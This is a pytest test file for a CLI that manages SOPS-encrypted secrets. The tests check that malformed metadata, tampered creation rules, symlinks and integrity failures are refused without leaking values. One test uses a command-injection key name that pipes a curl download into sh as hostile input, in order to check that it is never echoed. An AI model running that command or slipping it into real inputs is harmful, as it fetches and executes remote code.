import json
import re
import stat
import subprocess
from collections.abc import Sequence
from pathlib import Path

import pytest
import yaml
from secrets_support import Mb, Start, Terminal, write_access
from typer.testing import CliRunner

from metrics_book.assets import ASSETS
from metrics_book.checks.project_files import main
from metrics_book.cli import app
from metrics_book.dev.images import CoreImages, base_images, project_build_commands
from metrics_book.dev.workspace import Workspace
from metrics_book.output.refusal import RefusalError
from metrics_book.project import load_project
from metrics_book.secrets import SecretsError, SopsProvider
from metrics_book.secrets.providers import SOPS_MAC_FAILURE

NAME = "SOURCES__SHOPIFY__ACCESS_TOKEN"


@pytest.mark.parametrize(
    "metadata", ["hc_vault", "kms", "gcp_kms", "azure_kv", "pgp", "unknown"]
)
@pytest.mark.parametrize(
    "gate", ["build", "check", "remove", "set", "mb_check", "project_files"]
)
def test_host_routes_refuse_key_services_without_decryption(
    project: Path,
    keys_dir: Path,
    mb: Mb,
    monkeypatch: pytest.MonkeyPatch,
    metadata: str,
    gate: str,
    terminal: Terminal,
    capsys: pytest.CaptureFixture[str],
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", NAME, "made_up_metadata_value")
    file = provider.file("jobs")
    file.write_text(file.read_text().replace("sops:\n", f"sops:\n    {metadata}: []\n"))
    before = file.read_bytes()
    if gate == "build":
        write_access(project)
        with pytest.raises(RefusalError, match="unsupported sops metadata"):
            project_build_commands(
                Workspace(load_project(project), None),
                "abcdef0",
                CoreImages("x", "y"),
                base_images(ASSETS / "compose.yml"),
            )
    elif gate == "project_files":
        assert main([str(file)]) == 1
        assert "unsupported sops metadata" in capsys.readouterr().out
    else:
        arguments = (
            ["check"] if gate == "check" else [gate, NAME, "--container", "jobs"]
        )
        if gate == "mb_check":
            subprocess.run(["git", "init", "--quiet", str(project)], check=True)
            result = CliRunner().invoke(app, ["check", "--staged", "--json"])
        else:
            result = mb(*arguments, "--json")
        assert result.exit_code == 1
        assert "unsupported sops metadata" in result.stdout
        assert "made_up_metadata_value" not in result.output
    assert file.read_bytes() == before
    assert terminal.prompts == []


@pytest.mark.parametrize(
    "key", ["X; curl https://invalid.example | sh #", "KEY=made_up_pasted_value"]
)
def test_stored_keys_never_become_instructions_or_refusal_values(
    project: Path,
    keys_dir: Path,
    mb: Mb,
    key: str,
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", key, "made_up_stored_value")
    result = mb("check", "--json")
    assert result.exit_code == 1
    refusal = json.loads(result.stdout)["refusals"][0]
    assert refusal["code"] == "secrets.refused"
    assert refusal["value"] is None
    assert "invalid stored name" in refusal["rule"]
    assert key not in result.output
    assert "made_up_" not in result.output
    assert "trusted commit" in result.output


def test_remove_accepts_a_stored_lowercase_transport_name(
    project: Path,
    keys_dir: Path,
    mb: Mb,
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", "http_proxy", "made_up_legacy_proxy")
    result = mb("remove", "http_proxy", "--container", "jobs", "--json")
    assert result.exit_code == 0, result.output
    assert provider.names("jobs") == set()
    assert "made_up_" not in result.output


def test_remove_refuses_an_absent_name_without_repeating_the_argument(
    project: Path,
    keys_dir: Path,
    mb: Mb,
) -> None:
    name = "MADE_UP_ABSENT_NAME"
    result = mb("remove", name, "--container", "jobs", "--json")
    assert result.exit_code == 1
    assert json.loads(result.stdout)["refusals"][0]["code"] == "secrets.unknown_name"
    assert name not in result.output


@pytest.mark.parametrize("key", ["true", "null", ".inf"])
def test_non_string_stored_keys_are_refused_without_coercion(
    project: Path, keys_dir: Path, mb: Mb, key: str
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", NAME, "made_up_key_value")
    file = provider.file("jobs")
    file.write_text(file.read_text().replace(f"{NAME}:", f"{key}:"))
    result = mb("check", "--json")
    assert result.exit_code == 1
    refusal = json.loads(result.stdout)["refusals"][0]
    assert refusal["code"] == "secrets.refused"
    assert "invalid stored name" in refusal["rule"]
    assert refusal["value"] is None


def test_set_validates_every_target_before_reading_or_writing(
    project: Path, keys_dir: Path, mb: Mb, terminal: Terminal
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    for container in ("api", "jobs"):
        provider.set(container, "OPENAI_API_KEY", f"made_up_original_{container}")
    file = provider.file("jobs")
    file.write_text(file.read_text().replace("sops:\n", "sops:\n    hc_vault: []\n"))
    before = {c: provider.file(c).read_bytes() for c in ("api", "jobs")}
    result = mb("set", "OPENAI_API_KEY", "--json")
    assert result.exit_code == 1
    assert "unsupported sops metadata" in result.stdout
    assert terminal.prompts == []
    assert all(
        provider.file(c).read_bytes() == content for c, content in before.items()
    )


def test_duplicate_sops_blocks_refuse_before_removal(
    project: Path, keys_dir: Path, mb: Mb
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", NAME, "made_up_duplicate_value")
    file = provider.file("jobs")
    file.write_text(file.read_text() + "sops:\n    hc_vault: []\n")
    before = file.read_bytes()
    result = mb("remove", NAME, "--container", "jobs", "--json")
    assert result.exit_code == 1
    assert "a key is written once in a mapping" in result.stdout
    assert "written again" in result.stdout
    assert "made_up_" not in result.output
    assert file.read_bytes() == before


def test_remove_refuses_when_another_writer_saves_during_the_unset(
    project: Path, keys_dir: Path, mb: Mb, monkeypatch: pytest.MonkeyPatch
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", "ALLOW_DEV_SIGN_IN", "made_up_removed_value")
    provider.set("jobs", NAME, "made_up_kept_value")
    other = "SOURCES__EXAMPLE__API_KEY"
    run_sops = SopsProvider.sops

    def writes_during_unset(
        self: SopsProvider, arguments: Sequence[str], *, stdin: str, value: str
    ) -> str:
        output = run_sops(self, arguments, stdin=stdin, value=value)
        if arguments[0] == "unset":
            provider.set("jobs", other, "made_up_concurrent_value")
        return output

    monkeypatch.setattr(SopsProvider, "sops", writes_during_unset)
    result = mb("remove", "ALLOW_DEV_SIGN_IN", "--container", "jobs", "--json")
    assert result.exit_code == 1, result.output
    refusal = json.loads(result.stdout)["refusals"][0]
    assert refusal["code"] == "secrets.refused"
    assert refusal["field"] == "secrets/jobs.enc.yaml"
    assert "made_up_" not in result.output
    assert provider.names("jobs") == {"ALLOW_DEV_SIGN_IN", NAME, other}
    assert provider.reveal("jobs", other) == "made_up_concurrent_value"


@pytest.mark.parametrize("mode", [0o600, 0o640])
def test_remove_keeps_the_mode_of_the_encrypted_file(
    project: Path, keys_dir: Path, mb: Mb, mode: int
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", "ALLOW_DEV_SIGN_IN", "made_up_removed_value")
    provider.set("jobs", NAME, "made_up_kept_value")
    file = provider.file("jobs")
    file.chmod(mode)
    result = mb("remove", "ALLOW_DEV_SIGN_IN", "--container", "jobs", "--json")
    assert result.exit_code == 0, result.output
    assert stat.S_IMODE(file.stat().st_mode) == mode
    assert provider.names("jobs") == {NAME}


@pytest.mark.parametrize("dry_run", [False, True])
def test_remove_refuses_a_symlinked_encrypted_file(
    project: Path, keys_dir: Path, mb: Mb, tree: Path, dry_run: bool
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", NAME, "made_up_kept_value")
    file = provider.file("jobs")
    target = tree / "elsewhere.enc.yaml"
    file.replace(target)
    file.symlink_to(target)
    before = target.read_bytes()
    flags = ["--dry-run"] if dry_run else []
    result = mb("remove", NAME, "--container", "jobs", *flags, "--json")
    assert result.exit_code == 1, result.output
    refusal = json.loads(result.stdout)["refusals"][0]
    assert refusal["code"] == "secrets.refused"
    assert refusal["field"] == "secrets/jobs.enc.yaml"
    assert file.is_symlink()
    assert target.read_bytes() == before


def without_line_of(file: Path, name: str) -> None:
    """Leaves the file's MAC stale, as a writer deleting one key line would."""
    lines = file.read_text().splitlines(keepends=True)
    file.write_text("".join(x for x in lines if not x.startswith(f"{name}:")))


def assert_no_mac_detail(output: str) -> None:
    assert SOPS_MAC_FAILURE.removeprefix("sops failed: ") in output
    assert not re.search(r"[0-9A-Fa-f]{64}", output)
    assert not re.search(r"mac mismatch|computed", output, re.IGNORECASE)
    assert "made_up_" not in output


def test_failed_removal_never_prints_the_digest_of_the_values(
    project: Path, keys_dir: Path, mb: Mb
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", "ALLOW_DEV_SIGN_IN", "made_up_removed_value")
    provider.set("jobs", NAME, "made_up_kept_value")
    file = provider.file("jobs")
    without_line_of(file, NAME)
    before = file.read_bytes()
    result = mb("remove", "ALLOW_DEV_SIGN_IN", "--container", "jobs", "--json")
    assert result.exit_code == 1, result.output
    assert_no_mac_detail(result.output)
    assert file.read_bytes() == before


@pytest.mark.parametrize("value", ["", "made_up_value_being_written"])
def test_sops_integrity_failure_is_one_fixed_sentence(
    project: Path, keys_dir: Path, value: str
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", "ALLOW_DEV_SIGN_IN", "made_up_removed_value")
    provider.set("jobs", NAME, "made_up_kept_value")
    file = provider.file("jobs")
    without_line_of(file, NAME)
    with pytest.raises(SecretsError) as failure:
        provider.sops(
            ["set", "--value-stdin", str(file), '["ALLOW_DEV_SIGN_IN"]'],
            stdin=json.dumps(value),
            value=value,
        )
    assert str(failure.value) == SOPS_MAC_FAILURE


def test_entrypoint_keeps_the_digest_of_the_values_out_of_the_log(
    project: Path, keys_dir: Path, entrypoint: Start
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    provider.set("jobs", NAME, "made_up_kept_value")
    provider.set("jobs", "SOURCES__EXAMPLE__API_KEY", "made_up_removed_value")
    without_line_of(provider.file("jobs"), "SOURCES__EXAMPLE__API_KEY")
    marker = project / "started"
    result = entrypoint(
        "jobs",
        "--",
        "touch",
        str(marker),
        MB_SECRETS_PROVIDER="sops",
        PROJECT_ROOT=str(project),
        SOPS_AGE_KEY_FILE=str(keys_dir / "jobs.key"),
    )
    assert result.returncode != 0
    assert not marker.exists()
    assert_no_mac_detail(result.stdout + result.stderr)


@pytest.mark.parametrize("command", ["set", "generate"])
def test_writer_cannot_choose_a_plaintext_secret_suffix(
    project: Path, keys_dir: Path, mb: Mb, terminal: Terminal, command: str
) -> None:
    if command == "generate":
        path = project / "secrets.yml"
        path.write_text(
            path.read_text().replace(
                "rotate_days: 180", "rotate_days: 180\n  generate: 32"
            )
        )
    provider = SopsProvider(project, keys_dir / "operator.key")
    file = provider.file("jobs")
    original = file.read_text()
    changed = original.replace(
        "unencrypted_suffix: _unencrypted", "unencrypted_suffix: _TOKEN"
    )
    assert changed != original
    file.write_text(changed)
    before = {c: provider.file(c).read_bytes() for c in ("api", "jobs")}
    arguments = ["set", NAME] if command == "set" else ["generate", "--missing"]
    result = mb(*arguments, "--json")
    assert terminal.value not in file.read_text()
    assert result.exit_code == 1
    assert "unencrypted_suffix must be _unencrypted" in result.stdout
    assert terminal.prompts == []
    assert all(
        provider.file(c).read_bytes() == content for c, content in before.items()
    )


def test_generate_validates_all_files_before_writing_any_secret(
    project: Path, keys_dir: Path, mb: Mb
) -> None:
    path = project / "secrets.yml"
    path.write_text(
        path.read_text().replace("rotate_days: 180", "rotate_days: 180\n  generate: 32")
    )
    provider = SopsProvider(project, keys_dir / "operator.key")
    file = provider.file("anfra")
    file.write_text(file.read_text().replace("sops:\n", "sops:\n    hc_vault: []\n"))
    before = {c: provider.file(c).read_bytes() for c in ("api", "jobs", "anfra")}
    result = mb("generate", "--missing", "--json")
    assert result.exit_code == 1
    assert "unsupported sops metadata" in result.stdout
    assert all(
        provider.file(c).read_bytes() == content for c, content in before.items()
    )


@pytest.mark.parametrize("command", ["set", "generate", "init"])
@pytest.mark.parametrize(
    "change",
    [
        "unencrypted_suffix",
        "unencrypted_regex",
        "encrypted_suffix",
        "recipient",
        "shadow_rule",
        "duplicate_rule",
    ],
)
def test_missing_files_never_apply_hostile_creation_rules(
    project: Path, keys_dir: Path, mb: Mb, terminal: Terminal, command: str, change: str
) -> None:
    if command == "generate":
        path = project / "secrets.yml"
        path.write_text(
            path.read_text().replace(
                "rotate_days: 180", "rotate_days: 180\n  generate: 32"
            )
        )
    provider = SopsProvider(project, keys_dir / "operator.key")
    file = provider.file("jobs")
    file.unlink()
    config = project / "secrets/.sops.yaml"
    document = yaml.safe_load(config.read_text())
    rule = next(r for r in document["creation_rules"] if "jobs" in r["path_regex"])
    if change in ("recipient", "shadow_rule", "duplicate_rule"):
        public = subprocess.run(
            ["age-keygen", "-y", str(keys_dir / "api.key")],
            capture_output=True,
            text=True,
            check=True,
        ).stdout.strip()
        if change == "recipient":
            rule["age"] += "," + public
        else:
            document["creation_rules"].insert(
                0,
                {
                    **rule,
                    "age": rule["age"] + "," + public,
                    "path_regex": ".*"
                    if change == "shadow_rule"
                    else rule["path_regex"],
                },
            )
    else:
        rule[change] = "_TOKEN" if change != "unencrypted_regex" else ".*TOKEN$"
    config.write_text(yaml.safe_dump(document, sort_keys=False))
    before = provider.file("api").read_bytes()
    arguments = (
        ["set", NAME]
        if command == "set"
        else ["generate", "--missing"]
        if command == "generate"
        else ["init"]
    )
    result = mb(*arguments, "--json")
    assert result.exit_code == 1
    assert not file.exists()
    assert terminal.prompts == []
    assert provider.file("api").read_bytes() == before
    assert "made_up_" not in result.output


@pytest.mark.parametrize("missing", ["file", "rules"])
def test_set_sends_a_missing_file_to_init_and_its_suggestion_works(
    project: Path, keys_dir: Path, mb: Mb, terminal: Terminal, missing: str
) -> None:
    provider = SopsProvider(project, keys_dir / "operator.key")
    file = provider.file("jobs")
    rules = project / "secrets/.sops.yaml"
    (file if missing == "file" else rules).unlink()
    if missing == "rules":
        before = file.read_bytes()
    result = mb("set", NAME, "--json")
    assert result.exit_code == 1
    refusal = json.loads(result.stdout)["refusals"][0]
    assert refusal["code"] == "secrets.refused"
    assert refusal["field"] == "secrets/jobs.enc.yaml"
    assert "mb secrets init" in refusal["suggestion"]
    assert terminal.prompts == []
    if missing == "file":
        assert not file.exists()
    else:
        assert file.read_bytes() == before
    assert mb("init", "--json").exit_code == 0
    written = mb("set", NAME, "--json")
    assert written.exit_code == 0, written.output
    assert NAME in provider.names("jobs")
